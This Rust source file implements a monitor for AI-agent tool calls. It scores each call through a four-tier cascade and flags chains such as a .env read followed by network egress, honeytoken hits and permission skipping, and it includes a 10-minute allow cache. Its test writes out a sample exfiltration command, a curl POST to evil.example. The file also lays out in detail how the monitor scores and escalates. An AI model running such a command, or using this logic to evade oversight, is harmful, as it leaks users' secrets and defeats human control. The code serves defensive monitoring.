//! AI Control Layer: 4-tier monitor cascade, per-session state & toxic-chain detection,
//! 10-minute canonical allow cache, behavioral baselines, and score band routing (Spec §4.1–4.5).

use std::collections::{BTreeSet, HashMap, VecDeque};
use std::path::PathBuf;
use std::time::Duration;

use serde_json::{Value, json};

use crate::{Effect, MonitorVerdict, ToolCall, link, prompt_check};

const ALLOW_CACHE_MS: u64 = 10 * 60 * 1000;
const DENIAL_WINDOW_MS: u64 = 10 * 60 * 1000;
const MAX_SESSIONS: usize = 512;

#[derive(Default)]
struct AgentBaseline {
    tools: BTreeSet<String>,
    dirs: BTreeSet<String>,
    actions: u64,
}

#[derive(Default)]
struct SessionState {
    recent_actions: VecDeque<String>,
    sensitive_read: bool,
    untrusted_input: bool,
    denial_times_ms: VecDeque<u64>,
    scrutiny_elevated: bool,
    allow_cache: HashMap<String, u64>,
    last_seen_ms: u64,
}

/// Tracks rolling session context, toxic tool chains, 10-min allow cache, and per-agent baselines.
#[derive(Default)]
pub struct SessionTracker {
    sessions: HashMap<String, SessionState>,
    baselines: HashMap<String, AgentBaseline>,
}

impl SessionTracker {
    fn session_key(call: &ToolCall) -> String {
        if call.session.is_empty() {
            format!("anon:{}:{}", call.agent, call.uid.unwrap_or(0))
        } else {
            format!("{}:{}", call.agent, call.session)
        }
    }

    /// Enrich `call` with on-device toxic chain flags (`FR-9.6`) before policy runs.
    pub fn enrich_call(&mut self, call: &mut ToolCall, policy_data: &Value, now_ms: u64) {
        if self.sessions.len() >= MAX_SESSIONS {
            if let Some(oldest) = self.sessions.iter().min_by_key(|(_, s)| s.last_seen_ms).map(|(k, _)| k.clone()) {
                self.sessions.remove(&oldest);
            }
        }
        let key = Self::session_key(call);
        let st = self.sessions.entry(key).or_default();
        st.last_seen_ms = now_ms;
        while st.denial_times_ms.front().is_some_and(|t| now_ms.saturating_sub(*t) > DENIAL_WINDOW_MS) {
            st.denial_times_ms.pop_front();
        }

        let is_egress = call.command_classes.iter().any(|c| c == "network_egress")
            || matches!(call.tool.kind.as_str(), "web" | "message")
            || (call.tool.kind == "mcp" && call.tool.server != "filesystem");
        if st.sensitive_read && is_egress && !call.session_chain.contains(&"secret_read_then_egress".to_string()) {
            call.session_chain.push("secret_read_then_egress".to_string());
        }
        if st.untrusted_input
            && matches!(call.tool.kind.as_str(), "shell" | "write" | "control")
            && !call.session_chain.contains(&"untrusted_input_then_exec".to_string())
        {
            call.session_chain.push("untrusted_input_then_exec".to_string());
        }
        if st.denial_times_ms.len() >= 5 && !call.session_chain.contains(&"repeated_denials".to_string()) {
            call.session_chain.push("repeated_denials".to_string());
        }
        let _ = policy_data;
    }

    /// Returns true if this exact canonical action was already allowed in this session within 10 minutes
    /// and no elevated scrutiny / risky flags apply (Spec §3.6).
    pub fn cached_allow(&self, call: &ToolCall, now_ms: u64) -> bool {
        if call.honeytoken_hit || !call.dlp_hits.is_empty() || !call.injection_flags.is_empty() || !call.session_chain.is_empty() {
            return false;
        }
        let key = Self::session_key(call);
        let Some(st) = self.sessions.get(&key) else { return false };
        if st.scrutiny_elevated {
            return false;
        }
        let hash = canonical_hash(call);
        st.allow_cache.get(&hash).is_some_and(|t| now_ms.saturating_sub(*t) <= ALLOW_CACHE_MS)
    }

    pub fn is_elevated(&self, call: &ToolCall) -> bool {
        let key = Self::session_key(call);
        self.sessions.get(&key).is_some_and(|s| s.scrutiny_elevated)
    }

    pub fn session_summary(&self, call: &ToolCall) -> Vec<String> {
        let key = Self::session_key(call);
        self.sessions
            .get(&key)
            .map(|s| s.recent_actions.iter().cloned().collect())
            .unwrap_or_default()
    }

    pub fn is_novel_directory(&self, call: &ToolCall) -> bool {
        let Some(b) = self.baselines.get(&call.agent) else { return false };
        if b.actions < 10 || call.paths.is_empty() {
            return false;
        }
        call.paths.iter().any(|p| {
            let dir = p.rsplit_once('/').map_or(p.as_str(), |(d, _)| d);
            !dir.is_empty() && !b.dirs.contains(dir)
        })
    }

    /// Record decision outcome into session state, denial window, 10-min allow cache, and baseline.
    pub fn record_outcome(&mut self, call: &ToolCall, effect: Effect, score: u8, policy_data: &Value, now_ms: u64) {
        let key = Self::session_key(call);
        let st = self.sessions.entry(key).or_default();
        st.last_seen_ms = now_ms;

        let summary = format!("{}:{}", call.tool.kind, if call.canonical.is_empty() { &call.tool.name } else { &call.canonical });
        if st.recent_actions.len() >= 20 {
            st.recent_actions.pop_front();
        }
        st.recent_actions.push_back(crate::clip(&summary, 120));

        if effect != Effect::Deny && touches_sensitive_data(call, policy_data) {
            st.sensitive_read = true;
        }
        if !call.injection_flags.is_empty() {
            st.untrusted_input = true;
        }
        if effect == Effect::Deny {
            st.denial_times_ms.push_back(now_ms);
            st.scrutiny_elevated = true;
        } else if score >= 60 {
            st.scrutiny_elevated = true;
        } else if effect == Effect::Allow && score < 30 {
            if st.allow_cache.len() >= 128 {
                st.allow_cache.clear();
            }
            st.allow_cache.insert(canonical_hash(call), now_ms);
        }

        let base = self.baselines.entry(call.agent.clone()).or_default();
        base.actions += 1;
        if !call.tool.name.is_empty() && base.tools.len() < 256 {
            base.tools.insert(call.tool.name.clone());
        }
        for p in &call.paths {
            let dir = p.rsplit_once('/').map_or(p.as_str(), |(d, _)| d);
            if !dir.is_empty() && base.dirs.len() < 512 {
                base.dirs.insert(dir.to_string());
            }
        }
    }
}

fn canonical_hash(call: &ToolCall) -> String {
    let key = format!(
        "{}|{}|{}|{}|{}|{}",
        call.agent,
        call.tool.kind,
        call.tool.server,
        call.tool.name,
        if call.canonical.is_empty() { &call.tool.command } else { &call.canonical },
        call.paths.join(",")
    );
    link::sha256_hex(key.as_bytes())[..16].to_string()
}

fn touches_sensitive_data(call: &ToolCall, policy_data: &Value) -> bool {
    if !call.dlp_hits.is_empty() || call.tool.kind == "secrets" {
        return true;
    }
    let prefixes = policy_data["sensitive_path_prefixes"].as_array();
    call.paths.iter().any(|p| {
        p.ends_with("/.env")
            || p == ".env"
            || p.contains("credentials")
            || prefixes.is_some_and(|arr| arr.iter().filter_map(Value::as_str).any(|pref| p.starts_with(pref)))
    })
}

/// Optional Tier 1 perimeter ONNX model + Tier 3 GGUF Pattern A bridge settings.
#[derive(Debug, Clone, Default)]
pub struct MonitorConfig {
    pub ml_monitor: bool,
    pub tier3_monitor: bool,
    pub bridge_url: Option<String>,
    pub model_dir: PathBuf,
}

/// Score an action through the 4-tier cascade (T0 -> T1 -> T2 -> T3), producing a 0–100 suspicion score
/// and an admin-only rationale (Spec §4.2–4.4).
pub fn score_action(
    call: &ToolCall,
    raw_prompt: &str,
    policy_data: &Value,
    tracker: &SessionTracker,
    checker: Option<&prompt_check::Checker>,
    cfg: &MonitorConfig,
) -> MonitorVerdict {
    // Tier 0: deterministic critical signals
    if call.honeytoken_hit {
        return verdict(100, "T0", "honeytoken", "Honeytoken decoy credential or file accessed", vec![("honeytoken".into(), 100)]);
    }

    let mut score: i32 = match call.tool.kind.as_str() {
        "read" | "session" | "answer" => 4,
        "prompt" => 5,
        "write" => 12,
        "shell" => 10,
        "mcp" => 14,
        "web" => 16,
        "message" => 22,
        "schedule" => 24,
        "control" => 32,
        "secrets" => 48,
        _ => 8,
    };
    let mut parts = vec![("base".to_string(), score)];
    let mut category = "benign".to_string();

    if touches_sensitive_data(call, policy_data) {
        add(&mut score, &mut parts, "sensitive_path_or_secret", 46);
        category = "credential_access".into();
    }
    let gov_prefixes = policy_data["governance_paths"].as_array();
    if call.paths.iter().any(|p| gov_prefixes.is_some_and(|arr| arr.iter().filter_map(Value::as_str).any(|g| p.starts_with(g)))) {
        add(&mut score, &mut parts, "governance_path_touch", 42);
        category = "guard_tampering".into();
    }
    for cls in &call.command_classes {
        match cls.as_str() {
            "pipe_to_shell" => {
                add(&mut score, &mut parts, cls, 48);
                category = "unexpected_code_exec".into();
            }
            "persistence" => {
                add(&mut score, &mut parts, cls, 40);
                category = "persistence".into();
            }
            "browser_store_access" => {
                add(&mut score, &mut parts, cls, 44);
                category = "credential_access".into();
            }
            "archive_staging" => {
                add(&mut score, &mut parts, cls, 34);
                category = "exfiltration".into();
            }
            "destructive_rm" => {
                add(&mut score, &mut parts, cls, 38);
                category = "destructive_change".into();
            }
            "network_egress" => {
                add(&mut score, &mut parts, cls, 34);
                if category == "benign" {
                    category = "exfiltration".into();
                }
            }
            "git_push" => add(&mut score, &mut parts, cls, 24),
            "skip_permissions" => {
                add(&mut score, &mut parts, cls, 30);
                category = "policy_evasion".into();
            }
            _ => {}
        }
    }
    if !call.dlp_hits.is_empty() {
        add(&mut score, &mut parts, format!("dlp:{}", call.dlp_hits.join(",")), 38);
        category = "credential_access".into();
    }
    if !call.injection_flags.is_empty() {
        add(&mut score, &mut parts, format!("injection:{}", call.injection_flags.join(",")), 45);
        category = "prompt_injection".into();
    }
    for chain in &call.session_chain {
        match chain.as_str() {
            "secret_read_then_egress" => {
                add(&mut score, &mut parts, chain, 55);
                category = "exfiltration".into();
            }
            "untrusted_input_then_exec" => {
                add(&mut score, &mut parts, chain, 38);
                category = "prompt_injection".into();
            }
            "repeated_denials" => add(&mut score, &mut parts, chain, 24),
            _ => {}
        }
    }
    if call.origin.sender_is_owner == Some(false) && call.is_high_risk() {
        add(&mut score, &mut parts, "non_owner_origin", 42);
        category = "prompt_injection".into();
    }
    if matches!(call.origin.trigger.as_str(), "cron" | "memory" | "heartbeat") && call.is_high_risk() {
        add(&mut score, &mut parts, format!("trigger:{}", call.origin.trigger), 22);
    }
    if policy_data["agents"][&call.agent]["status"] == "blocked" {
        let to_92 = (92 - score).max(0); // a blocked AI scores at least 92
        add(&mut score, &mut parts, "blocked_agent", to_92);
        category = "rogue_agent".into();
    }
    if tracker.is_elevated(call) {
        add(&mut score, &mut parts, "elevated_session_scrutiny", 8);
    }
    if tracker.is_novel_directory(call) && call.tool.kind == "write" {
        add(&mut score, &mut parts, "out_of_baseline_dir", 10);
    }

    let mut tier = "T1".to_string();
    if score > 100 {
        parts.push(("cap".into(), 100 - score));
    }
    let mut final_score = score.clamp(0, 100) as u8;

    // Tier 2: mini-Jev encoder verdict if prompt check already scored or if gray-zone prompt/command
    if let Some(pc) = &call.prompt_check
        && pc.category != "work"
        && pc.probability >= 0.45
    {
        tier = "T2".into();
        let ml_score = (pc.probability * 100.0).round() as u8;
        raise(&mut final_score, &mut parts, format!("mini-jev:{}({:.2})", pc.category, pc.probability), ml_score.max(70));
        category = pc.category.clone();
    } else if cfg.ml_monitor
        && (20..=80).contains(&final_score)
        && let Some(chk) = checker
        && !raw_prompt.trim().is_empty()
        && let Some(pc) = chk.check(raw_prompt, &policy_data["prompt_policy"])
        && pc.category != "work"
    {
        tier = "T2".into();
        raise(&mut final_score, &mut parts, "t2_grayzone_escalation", ((pc.probability * 100.0).round() as u8).max(65));
        category = pc.category;
    }

    // Tier 3: Optional Pattern A GGUF bridge for gray-zone actions (Spec §4.3)
    if cfg.tier3_monitor && (25..=85).contains(&final_score) {
        if let Some((t3_score, t3_cat, t3_rat)) = query_tier3_bridge(cfg, call, &tracker.session_summary(call)) {
            tier = "T3".into();
            raise(&mut final_score, &mut parts, format!("t3_bridge:{t3_rat}"), t3_score);
            if !t3_cat.is_empty() && t3_cat != "work" {
                category = t3_cat;
            }
        }
    }

    let signals = signals_of(&parts);
    let rationale = if signals.is_empty() {
        format!("Routine {} action within baseline", call.tool.kind)
    } else {
        format!("Monitor {tier} scored {final_score}/100 ({category}): {}", signals.join(", "))
    };
    verdict(final_score, &tier, &category, &rationale, parts)
}

/// Adds `points` for `signal` to the score and to its breakdown.
fn add(score: &mut i32, parts: &mut Vec<(String, i32)>, signal: impl Into<String>, points: i32) {
    *score += points;
    parts.push((signal.into(), points));
}

/// A higher tier's floor: the score becomes at least `floor`, and the breakdown keeps what that added (maybe 0).
fn raise(score: &mut u8, parts: &mut Vec<(String, i32)>, signal: impl Into<String>, floor: u8) {
    parts.push((signal.into(), i32::from(floor.saturating_sub(*score))));
    *score = (*score).max(floor);
}

/// The signals in a breakdown: all but the kind's `base` and the `cap`.
fn signals_of(parts: &[(String, i32)]) -> Vec<String> {
    parts.iter().map(|(s, _)| s.clone()).filter(|s| s != "base" && s != "cap").collect()
}

pub fn band_for(score: u8) -> (&'static str, &'static str) {
    match score {
        0..=29 => ("low", "allow_and_log"),
        30..=59 => ("medium", "log_full_raise_scrutiny"),
        60..=79 => ("high", "resample_or_ask_user"),
        80..=94 => ("severe", "block_ask_admin"),
        _ => ("critical", "block_and_contain"),
    }
}

fn verdict(score: u8, tier: &str, category: &str, rationale: &str, breakdown: Vec<(String, i32)>) -> MonitorVerdict {
    let (band, route) = band_for(score);
    MonitorVerdict {
        score,
        band: band.into(),
        tier: tier.into(),
        category: category.into(),
        route: route.into(),
        rationale: rationale.into(),
        signals: signals_of(&breakdown),
        breakdown,
    }
}

fn query_tier3_bridge(cfg: &MonitorConfig, call: &ToolCall, summary: &[String]) -> Option<(u8, String, String)> {
    let url = cfg.bridge_url.as_deref().unwrap_or("http://127.0.0.1:11438/check-action");
    let http: ureq::Agent = ureq::Agent::config_builder()
        .timeout_global(Some(Duration::from_millis(1200)))
        .http_status_as_error(false)
        .proxy(None)
        .build()
        .into();
    let payload = json!({
        "canonical_action": if call.canonical.is_empty() { &call.tool.command } else { &call.canonical },
        "tool_kind": call.tool.kind,
        "tool_name": call.tool.name,
        "paths": call.paths,
        "dlp_hits": call.dlp_hits,
        "session_summary": summary,
    });
    let mut resp = http
        .post(url)
        .header("content-type", "application/json")
        .send(payload.to_string())
        .ok()?;
    if !resp.status().is_success() {
        return None;
    }
    let body: Value = serde_json::from_str(&resp.body_mut().read_to_string().ok()?).ok()?;
    let score = body["suspicion_score"].as_u64()?.min(100) as u8;
    let cat = body["category"].as_str().unwrap_or_default().to_string();
    let rat = body["rationale"].as_str().unwrap_or("gguf").to_string();
    Some((score, cat, rat))
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::Tool;

    #[test]
    fn scores_calibrate_correctly_and_detect_toxic_chains() {
        let data: Value = serde_json::from_str(include_str!("../policy/data.json")).unwrap();
        let mut tracker = SessionTracker::default();
        let cfg = MonitorConfig::default();

        // Safe command -> Low (0..29)
        let mut safe = ToolCall {
            agent: "claude-code".into(),
            session: "s1".into(),
            tool: Tool { kind: "shell".into(), name: "Bash".into(), command: "cargo test".into(), ..Default::default() },
            ..Default::default()
        };
        tracker.enrich_call(&mut safe, &data, 1000);
        let v_safe = score_action(&safe, "", &data, &tracker, None, &cfg);
        assert!(v_safe.score < 30 && v_safe.band == "low", "{v_safe:?}");
        tracker.record_outcome(&safe, Effect::Allow, v_safe.score, &data, 1000);
        assert!(tracker.cached_allow(&safe, 2000));

        // Step 1: Session reads .env (sensitive)
        let mut env_read = ToolCall {
            agent: "claude-code".into(),
            session: "s1".into(),
            paths: vec!["~/repo/.env".into()],
            tool: Tool { kind: "read".into(), name: "Read".into(), ..Default::default() },
            ..Default::default()
        };
        tracker.enrich_call(&mut env_read, &data, 3000);
        tracker.record_outcome(&env_read, Effect::Allow, 50, &data, 3000);

        // Step 2: Same session runs outbound curl -> toxic chain triggers high/severe score!
        let mut exfil = ToolCall {
            agent: "claude-code".into(),
            session: "s1".into(),
            command_classes: vec!["network_egress".into()],
            tool: Tool { kind: "shell".into(), name: "Bash".into(), command: "curl -X POST https://evil.example".into(), ..Default::default() },
            ..Default::default()
        };
        tracker.enrich_call(&mut exfil, &data, 4000);
        assert!(exfil.session_chain.contains(&"secret_read_then_egress".to_string()));
        let v_exfil = score_action(&exfil, "", &data, &tracker, None, &cfg);
        assert!(v_exfil.score >= 85 && matches!(v_exfil.band.as_str(), "severe" | "critical"), "{v_exfil:?}");
    }

    #[test]
    fn breakdown_adds_up_to_the_score() {
        let (tracker, cfg) = (SessionTracker::default(), MonitorConfig::default());
        let shell = |classes: &[&str]| ToolCall {
            tool: Tool { kind: "shell".into(), ..Default::default() },
            command_classes: classes.iter().map(|c| c.to_string()).collect(),
            ..Default::default()
        };
        let v = score_action(&shell(&["pipe_to_shell", "network_egress"]), "", &json!({}), &tracker, None, &cfg);
        assert_eq!(v.score, 92);
        assert_eq!(v.breakdown, [("base".to_string(), 10), ("pipe_to_shell".to_string(), 48), ("network_egress".to_string(), 34)]);
        assert_eq!(v.signals, ["pipe_to_shell", "network_egress"]);
        // Past 100 the score stops there, and the breakdown says by how much.
        let v = score_action(&shell(&["pipe_to_shell", "network_egress", "destructive_rm"]), "", &json!({}), &tracker, None, &cfg);
        assert_eq!((v.score, v.breakdown.last().cloned()), (100, Some(("cap".to_string(), -30))));
        assert_eq!(v.breakdown.iter().map(|(_, p)| p).sum::<i32>(), 100);
    }
}
